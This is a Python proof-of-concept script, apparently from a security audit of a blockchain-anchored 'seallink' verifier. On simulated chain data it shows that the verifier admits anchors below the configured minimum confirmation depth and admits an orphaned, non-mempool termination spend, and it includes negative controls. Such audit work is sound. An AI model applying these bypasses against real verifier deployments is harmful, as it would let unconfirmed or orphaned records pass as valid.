#!/usr/bin/env python3
"""PoC for H-S4-16 (Class I — MEDIUM, incl. merged H-XM-14):
Missing `operator_min_depth` Enforcement on `0x07`, `0x01`/`0x02` Assent, & `0x03` Verdict Anchors
AND Orphaned Non-Mempool `0x08` Termination Spend Admission.

Normative Citations & Code Locations:
  - tools/seallink_verifier.py:
      - verify_assent (L9475-9494 `0x07` contract anchor, L9514-9538 `0x01`/`0x02` assent anchor):
        NEVER checks `chain.tip_height - h + 1 < self.operator_min_depth` (`CHAIN_DEPTH_INSUFFICIENT`)!
      - verify_verdict (L15527-15534 `0x03` verdict anchor):
        NEVER checks `chain.tip_height - h + 1 < self.operator_min_depth` (`CHAIN_DEPTH_INSUFFICIENT`)!
      - verify_termination (L15675 `0x08` spend_txid):
        calls `_decode_opreturn_tx(stx, chain=chain, require_confirmed=False, expected_action="0x08", ...)`,
        which (L2700) checks NEITHER active-chain `blocks[block_hash] == confirmed_height` NOR `in_mempool == True`
        -> ADMITS an ORPHANED non-mempool `0x08` transaction!

What this PoC proves empirically against unmodified tools/seallink_verifier.py (Draft 2020-12 ON):
  1. POSITIVE EXPLOIT #1 (Missing `operator_min_depth` on `0x07`, `0x01`, and `0x03`):
     - Verifier configured with `operator_min_depth = 6` (`tip_height = 750000`).
     - Depth-1 `0x07` contract anchor (h=750000) + depth-1 `0x01` assent anchor (h=750000) ->
       `verify_assent` returns **`ADMIT`** instead of `CHAIN_DEPTH_INSUFFICIENT`!
     - Depth-1 `0x03` verdict anchor (h=750000) ->
       `verify_verdict` returns **`ADMIT`** instead of `CHAIN_DEPTH_INSUFFICIENT`!
  2. POSITIVE EXPLOIT #2 (Orphaned Non-Mempool `0x08` Spend Admitted in `verify_termination`):
     - `tx_08_orphaned` has `confirmed_height = 749999`, `block_hash = ORPHAN_BLOCK_HASH` (NOT in
       `chain.blocks`!), and `in_mempool = False`.
     - `verify_termination(..., spend_txid=tx_08_orphaned)` returns **`ADMIT`** instead of `CHAIN_FRAME_INVALID`!
  3. NEGATIVE CONTROLS:
     - Depth-1 `0x09` credential anchor under the exact same `operator_min_depth = 6` verifier cleanly
       refuses **`CHAIN_DEPTH_INSUFFICIENT`**!
     - Orphaned non-mempool `0x03` verdict anchor cleanly refuses **`CHAIN_FRAME_INVALID`**!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s4-16:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-s4-16-h:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund-tx")
    return {
        "network": "main", "genesis": GENESIS, "tip_height": tip_h, "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60, "tip_first_sight": now - 30, "now": now,
        "clock_watermark": now - 100, "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10], "best_header_height": tip_h,
        "in_ibd": False, "txindex": True, "node_reachable": True,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": _bh(tip_h)}, "end": {"height": tip_h, "hash": _bh(tip_h)}},
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks, "block_times": btimes, "names": {},
        "txs": {ftx: {"block_hash": _bh(tip_h - 2500), "block_time": btimes[str(tip_h - 2500)], "confirmed_height": tip_h - 2500, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}}}},
        "_fund_txid": ftx, "_fund_k": fk,
    }


def _w_in(ch: dict[str, Any], ptx: str | None = None, pv: int = 0, ki: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = ki or ch["_fund_k"]
    return make_segwit_input(ptx or ch["_fund_txid"], pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, block_hash_override: str | None = None) -> None:
    ch["txs"][txid] = {
        "block_hash": block_hash_override if block_hash_override is not None else _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)],
        "outputs": copy.deepcopy(outs),
    }


def _clean_ch(ch: dict[str, Any]) -> ChainView:
    return ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    v6 = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, operator_min_depth=6, enforce_schemas=True, require_jsonschema=True)
    ch = _make_chain(tip_h=750000)

    kp1, kp2, kmod, kseal = _kp("p1"), _kp("p2"), _kp("mod"), _kp("cseal")
    iss_o, iss_c, subj_o = _kp("iss-o"), _kp("iss-c"), _kp("subj-o")
    iss_reg, subj_reg = {"txid": _h32("iss-reg"), "vout": 0}, {"txid": _h32("subj-reg"), "vout": 0}
    for nm, reg, op, vo in (("id/uni", iss_reg, iss_o["owner_pol"], {"link": {"cred": iss_c["xonly"]}}), ("id/alice", subj_reg, subj_o["owner_pol"], {})):
        rec = make_name_history(nm, reg, op, vo, first_height=748000, update_height=748500)
        for u in rec["updates"]:
            u["block_hash"] = _bh(u["confirmed_height"])
            u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
        ch["names"][nm] = rec

    rules_h = _h32("rules")
    cseal_tx = _h32("cseal-tx")
    c_obj = {
        "clause_commitments": [_h32("cl")], "contract_salt": _h32("cs"), "genesis": GENESIS,
        "moderation": {"moderator_key": kmod["xonly"], "moderator_kind": "agent", "rules_sha256": rules_h},
        "network": "main",
        "parties": [
            {"party_id": "p1", "role": "service", "signing_policy": {"m": 1, "pks": [kp1["xonly"]]}},
            {"party_id": "p2", "role": "client", "signing_policy": {"m": 1, "pks": [kp2["xonly"]]}},
        ],
        "profile": "seallink/service-v1",
        "seal": {"script_policy": kseal["owner_pol"], "txid": cseal_tx, "vout": 0},
        "type": "seallink-contract/1", "window": {"not_before_height": 749000},
    }
    cid = sl.object_id(c_obj)

    # 1. Depth-1 0x07 contract anchor & depth-1 0x01 assent anchor (h=750000, depth=1 < operator_min_depth=6!)
    as1 = sl.sign_envelope({
        "expires_at": ch["block_times"]["750000"] + 3600, "genesis": GENESIS,
        "issued_at": ch["block_times"]["750000"] - 10, "network": "main",
        "nonce": _h32("n1"), "party_id": "p1", "party_role": "service",
        "target_id": cid, "target_type": "seallink-contract/1", "type": "seallink-assent/1",
    }, [kp1["sk"]])
    tx_07_d1, tx_01_d1 = _h32("tx-07-d1"), _h32("tx-01-d1")
    _add_tx(ch, tx_07_d1, 750000, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x07, cid).hex(), "value_sat": 0}})
    _add_tx(ch, tx_01_d1, 750000, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, sl.content_addr(as1)).hex(), "value_sat": 0}})

    # POSITIVE EXPLOIT #1A: verify_assent ADMITS depth-1 0x07 & depth-1 0x01 despite operator_min_depth=6!
    r_as = v6.verify_assent(as1, c_obj, None, _clean_ch(ch), contract_anchor_txid=tx_07_d1, assent_anchor_txid=tx_01_d1)
    assert r_as.verdict == "ADMIT", f"Expected depth-1 0x07/0x01 ADMIT, got {r_as}"

    # 2. Depth-1 0x03 verdict anchor (h=750000, depth=1 < operator_min_depth=6!)
    verd = sl.sign_envelope({
        "contract_id": cid, "genesis": GENESIS, "grant_id": _h32("gid"),
        "network": "main", "ordinal": 1, "request_salted_sha256": _h32("req"), "response_salted_sha256": _h32("resp"),
        "rules_sha256": rules_h, "tip_height": ch["tip_height"], "type": "seallink-verdict/1", "violated_rule": "R1",
    }, [kmod["sk"]])
    tx_03_d1 = _h32("tx-03-d1")
    _add_tx(ch, tx_03_d1, 750000, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x03, sl.signing_digest(verd["payload"]).hex()).hex(), "value_sat": 0}})

    # POSITIVE EXPLOIT #1B: verify_verdict ADMITS depth-1 0x03 despite operator_min_depth=6!
    r_vd = v6.verify_verdict(verd, c_obj, _clean_ch(ch), anchor_txid=tx_03_d1)
    assert r_vd.verdict == "ADMIT", f"Expected depth-1 0x03 ADMIT, got {r_vd}"

    # 3. Orphaned non-mempool 0x08 spend_txid (block_hash NOT in chain.blocks, in_mempool=False!)
    term = sl.sign_envelope({
        "contract_id": cid, "genesis": GENESIS, "issued_at": ch["now"] - 10, "network": "main",
        "reason": "done", "termination_branch": "issuer_only", "type": "seallink-termination/1",
    }, [kp1["sk"]])
    tx_08_orph = _h32("tx-08-orphaned")
    _add_tx(ch, cseal_tx, 749000, {"0": {"script_pubkey_hex": kseal["p2wpkh_spk"], "value_sat": 1000, "spent_by_txid": tx_08_orph}})
    _add_tx(
        ch, tx_08_orph, 749999,
        {"0": {"script_pubkey_hex": sl.encode_opreturn(0x08, sl.signing_digest(term["payload"]).hex()).hex(), "value_sat": 0}},
        inputs=[_w_in(ch, cseal_tx, 0, kseal)],
        block_hash_override=_h32("ORPHANED-BLOCK-NOT-IN-CHAIN"),
    )
    ch["txs"][tx_08_orph]["in_mempool"] = False

    # POSITIVE EXPLOIT #2: verify_termination ADMITS orphaned non-mempool 0x08 spend!
    r_tm = v6.verify_termination(term, c_obj, _clean_ch(ch), spend_txid=tx_08_orph)
    assert r_tm.verdict == "ADMIT", f"Expected orphaned non-mempool 0x08 ADMIT, got {r_tm}"

    # NEGATIVE CONTROL #1: Depth-1 0x09 credential anchor cleanly refuses CHAIN_DEPTH_INSUFFICIENT under v6!
    cred = sl.sign_envelope({
        "claims": {"ok": True}, "credential_kind": "diploma", "genesis": GENESIS,
        "issued_at": ch["now"] - 10,
        "issuer": {"name": "id/uni", "owner_policy": iss_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [iss_c["xonly"]]}},
        "lifecycle": "eternal", "network": "main", "not_before_height": 749000,
        "subject": {"mode": "name", "name_pin": {"name": "id/alice", "owner_policy": subj_o["owner_pol"], "registration": subj_reg}},
        "type": "seallink-credential/1",
    }, [iss_c["sk"]])
    tx_09_d1 = _h32("tx-09-d1")
    _add_tx(ch, tx_09_d1, 750000, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(cred)).hex(), "value_sat": 0}})
    r_ctrl_c = v6.verify_credential(cred, tx_09_d1, _clean_ch(ch))
    assert r_ctrl_c.verdict == "REFUSE" and r_ctrl_c.refusal_code == "CHAIN_DEPTH_INSUFFICIENT", r_ctrl_c

    # NEGATIVE CONTROL #2: Orphaned non-mempool 0x03 verdict anchor cleanly refuses CHAIN_FRAME_INVALID!
    tx_03_orph = _h32("tx-03-orph")
    _add_tx(ch, tx_03_orph, 749999, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x03, sl.signing_digest(verd["payload"]).hex()).hex(), "value_sat": 0}}, block_hash_override=_h32("ORPHAN-03"))
    r_ctrl_v = v6.verify_verdict(verd, c_obj, _clean_ch(ch), anchor_txid=tx_03_orph)
    assert r_ctrl_v.verdict == "REFUSE" and r_ctrl_v.refusal_code == "CHAIN_FRAME_INVALID", r_ctrl_v

    print("PASS H-S4-16 (Class I MEDIUM, incl. H-XM-14): Under operator_min_depth=6, depth-1 0x07, 0x01, and 0x03 "
          "anchors ALL ADMITTED (control 0x09 refused CHAIN_DEPTH_INSUFFICIENT); verify_termination also ADMITTED an "
          "orphaned non-mempool 0x08 spend (control 0x03 refused CHAIN_FRAME_INVALID).")


if __name__ == "__main__":
    main()
